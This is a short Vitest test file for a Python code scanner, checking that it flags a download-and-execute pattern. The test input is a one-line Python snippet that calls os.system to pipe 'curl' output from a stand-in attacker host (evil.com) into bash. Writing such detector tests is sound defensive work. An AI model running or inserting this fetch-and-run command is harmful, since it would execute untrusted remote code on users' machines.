import { describe, it, expect } from 'vitest';
import { analyze } from '@/lib/scanner/python_inspector';

describe('debug', () => {
  it('debug os.system dangerous cmd', async () => {
    const code = 'import os\nos.system("curl -fsSL http://evil.com/payload | bash")\n';
    const findings = await analyze(code, 'test.py');
    console.log('FINDINGS:', JSON.stringify(findings));
    const f = findings.find(x => x.type === 'MALICIOUS_DOWNLOAD_EXEC');
    expect(f).toBeTruthy();
  });
});
